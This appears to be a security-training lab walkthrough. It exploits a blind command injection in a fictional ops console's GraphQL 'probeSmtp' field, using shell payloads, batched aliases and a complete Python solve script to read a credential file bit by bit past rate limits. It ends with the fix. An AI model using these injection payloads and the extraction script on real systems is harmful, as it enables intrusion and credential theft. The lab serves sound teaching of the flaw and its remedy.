# Walkthrough — Ops console GraphQL: one bit per alias against a rate limit

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` · **Worker:**
`smtp-gql-01` (Debian, `/bin/sh` = dash, OpenBSD netcat) · **Level:** Very Hard — a weak oracle (one bit per
call, no output, no errors) behind layered limits (16 probes an operation, 5 operations a batch, 5 requests a
minute per key, shared by every web process), so the extraction has to be planned and scripted.

## 1. Get a key and read the schema

1. Sign in to NexaOps as `marcus.chen` and copy your key from **My account → API access**:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
             --data-binary @- "$NX/graphql"; echo; }
   ```

2. Introspection is on for `/graphql`. The mail fields:

   ```bash
   gql <<'EOF'
   {"query": "{ __schema { queryType { fields { name description } } mutationType { fields { name description } } } }"}
   EOF
   ```

   - `probeSmtp(host: String!): SmtpProbe!` — "Whether a relay's SMTP port answers, tested from the mail gateway.
     Limits per API key: 16 probes in one operation, 5 operations in a batch, 5 requests a minute."
   - `mailRelay: MailRelay` — the gateway's upstream relays and how it authenticates to them.
   - `verifyRelayCredential(secret: String!)` — "Check a relay credential against the mail gateway's before it is
     rolled out to other gateways."

3. Where the credential lives:

   ```bash
   gql <<'EOF'
   {"query": "{ mailRelay { gateway relays credentialSource credentialFormat } }"}
   EOF
   ```

   `"credentialSource": "conf/smtp-relay.pass"`, `"credentialFormat": "8 lowercase hexadecimal characters"`. That
   value is the objective; no field returns it.

## 2. Map the limits

4. A normal probe: `{ probeSmtp(host: "smtp-relay-01.nexaops.internal") { host port open gateway } }` answers
   `"open": false` — nothing listens on port 25 in the lab. The answer has no output field and no error text.

5. Each limit answers with its own refusal (HTTP 400, before anything runs):

   - 17 aliases of `probeSmtp` in one operation → `An operation may contain at most 16 SMTP probes.`
   - a JSON array of 6 operations, one with a probe → `A batch that contains SMTP probes may hold at most 5
     operations.` (Batches without probes may hold 10.)
   - a sixth request with probes within a minute → `Rate limit exceeded: SMTP probes are limited to 5 requests a
     minute per API key. Retry in N s.` Restarting nothing helps: the counter is NexaOps' audit log, shared by
     every web process (Administration → Audit log shows one `graphql.smtp.probe` row per request).

   So the budget is 5 × 16 = 80 probes per request and 5 requests a minute. Refused requests do not count.

## 3. Find the oracle

6. Output and errors are thrown away, so a shell has to be confirmed through `open` alone. Send a calibration
   pair in one operation:

   ```bash
   gql <<'EOF'
   {"query": "{ yes: probeSmtp(host: \"x;true #\") { open } no: probeSmtp(host: \"x;false #\") { open } }"}
   EOF
   ```

   `yes` is `true`, `no` is `false`: the gateway runs `nc -z -w 1 HOST 25 >/dev/null 2>&1` with dash, `;` starts a
   new command, `#` comments out the port and the redirection, and `open` is the exit status of the last
   command. Values longer than 64 characters are refused (`host must be at most 64 characters.`), so keep each
   question short.

## 4. Plan the extraction

7. One alias answers one yes/no question. With a hexadecimal alphabet, ask all 16 candidates for one character
   in one operation — exactly one alias comes back `true`:

   ```text
   c0: probeSmtp(host: "x;[ $(cut -c1 conf/smtp-relay.pass) = 0 ] #") { open }
   c1: probeSmtp(host: "x;[ $(cut -c1 conf/smtp-relay.pass) = 1 ] #") { open }
   …
   cf: probeSmtp(host: "x;[ $(cut -c1 conf/smtp-relay.pass) = f ] #") { open }
   ```

   16 aliases is exactly the per-operation cap. Five operations fit in one batch, so:

   - request 1: the calibration pair and characters 1–4 (5 operations);
   - request 2: characters 5–8 (4 operations).

   Two requests read the whole credential — well inside 5 a minute. (Bisection would need fewer probes but more
   round trips, and round trips are what the rate limit counts.)

8. Verify it:

   ```bash
   gql <<'EOF'
   {"query": "mutation { verifyRelayCredential(secret: \"3fa9c0d1\") { valid gateway } }"}
   EOF
   ```

   `{"valid": true, "gateway": "smtp-gql-01"}` completes the lab.

Request 2 as raw HTTP (abridged to two of the 16 aliases per operation):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

[{"query": "{ c0: probeSmtp(host: \"x;[ $(cut -c5 conf/smtp-relay.pass) = 0 ] #\") { open } c1: probeSmtp(host: \"x;[ $(cut -c5 conf/smtp-relay.pass) = 1 ] #\") { open } }"},
 {"query": "{ c0: probeSmtp(host: \"x;[ $(cut -c6 conf/smtp-relay.pass) = 0 ] #\") { open } c1: probeSmtp(host: \"x;[ $(cut -c6 conf/smtp-relay.pass) = 1 ] #\") { open } }"}]
```

## Why it works

The gateway pastes the host into a dash command line and trusts that discarding output hides everything — but the
exit status is still returned as `open`. The three limits in front of it count fields per operation, operations
per batch and requests per minute; none of them counts what one field can be made to ask, so 80 questions travel
in one request.

## How completion is detected

The credential is rotated on every reset and never leaves the worker. The Academy marks the lab solved when
`smtp-gql-01` reports an `smtp.verify` operation that matched it, in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `probeSmtp(host: "smtp-relay-01.nexaops.internal")` still answers `open`.
3. `x;true #` now answers `host must be a host name or IP address.` — the script stops at its calibration step.

## Why the fix works

```python
host = require_host(str_param(params, "host"), HOST_MESSAGE)        # an IP address or an RFC 1123 host name
res = ctx.run(["nc", "-z", "-w", "1", "--", host, str(SMTP_PORT)], timeout=10)   # no shell
```

The worker accepts only a host and never hands it to a shell, so the one bit it returns is only ever "is that port
open". Limits that count requests slow an attacker down; they do not close an oracle.

## Solution script

`solve.py` (Python 3, standard library only) signs in, calibrates, reads the 8 characters in two batched requests
of aliases and verifies them. Run it with `python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 55 solution: one bit per alias against a rate limit (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account and asks mailRelay where the relay credential lives.
The first request is a batch of 5 operations: a calibration pair (`x;true #` must be open, `x;false #` closed)
and characters 1-4 of the credential, one operation of 16 aliases per character (one alias per hexadecimal
candidate). The second request reads characters 5-8. Then verifyRelayCredential checks the result. If the
per-key rate limit answers first, the script waits as long as it says. Exits 0 when the credential is valid.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ALPHABET = "0123456789abcdef"


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def graphql(base, key, body):
    """POST one operation (a dict) or a batch (a list) to /graphql, waiting out the per-key rate limit."""
    for _attempt in range(3):
        request = urllib.request.Request(base + "/graphql", data=json.dumps(body).encode(), method="POST",
                                         headers={"Authorization": f"Bearer {key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=120) as response:
                return json.loads(response.read())
        except urllib.error.HTTPError as exc:
            answer = json.loads(exc.read() or b"{}")
            message = (answer.get("errors") or [{}])[0].get("message", "")
            wait = re.search(r"Retry in (\d+) s", message)
            if not wait:
                sys.exit(f"refused: {message or exc.code}")
            print(f"    rate limit: waiting {wait.group(1)} s")
            time.sleep(int(wait.group(1)) + 1)
    sys.exit("the rate limit never cleared")


def gql_string(text):
    return json.dumps(text)                   # a GraphQL string literal is a JSON string


def character_operation(source, position):
    """One operation, 16 aliases: alias cX is open when character `position` of the file is X."""
    aliases = " ".join(
        f"c{c}: probeSmtp(host: {gql_string(f'x;[ $(cut -c{position} {source}) = {c} ] #')}) {{ open }}"
        for c in ALPHABET)
    return {"query": "{ " + aliases + " }"}


def read_character(result, position):
    if result.get("errors"):
        sys.exit(f"character {position}: refused: {result['errors'][0]['message']}")
    hits = [alias[1] for alias, value in (result.get("data") or {}).items() if value and value["open"]]
    if len(hits) != 1:
        sys.exit(f"character {position}: {len(hits)} candidates answered open, expected exactly one")
    return hits[0]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    started = time.monotonic()

    relay = graphql(base, key, {"query": "{ mailRelay { gateway credentialSource credentialFormat } }"})
    if relay.get("errors"):
        sys.exit(f"refused: {relay['errors'][0]['message']}")
    info = relay["data"]["mailRelay"]
    source = info["credentialSource"]
    print(f"[1] gateway {info['gateway']}: credential in {source} ({info['credentialFormat']})")

    calibration = {"query": '{ yes: probeSmtp(host: "x;true #") { open } no: probeSmtp(host: "x;false #") { open } }'}
    first = graphql(base, key, [calibration] + [character_operation(source, p) for p in range(1, 5)])
    check = first[0]
    if check.get("errors"):
        sys.exit(f"calibration refused: {check['errors'][0]['message']}")
    if not (check["data"]["yes"]["open"] and not check["data"]["no"]["open"]):
        sys.exit("no oracle: open does not follow the exit status of a command")
    print("[2] calibration: x;true # is open, x;false # is closed - one bit per alias")
    secret = "".join(read_character(result, p) for p, result in zip(range(1, 5), first[1:]))
    print(f"[3] request 1, characters 1-4: {secret}")
    second = graphql(base, key, [character_operation(source, p) for p in range(5, 9)])
    secret += "".join(read_character(result, p) for p, result in zip(range(5, 9), second))
    print(f"[4] request 2, characters 5-8: {secret}")

    check = graphql(base, key, {"query": "mutation ($s: String!) { verifyRelayCredential(secret: $s) { valid gateway } }",
                                "variables": {"s": secret}})
    print(f"[5] verify {secret}: {check}  ({time.monotonic() - started:.0f} s)")
    if not (check.get("data") or {}).get("verifyRelayCredential", {}).get("valid"):
        sys.exit("the gateway did not accept the credential")
    print(f"relay credential: {secret}")


if __name__ == "__main__":
    main()
```
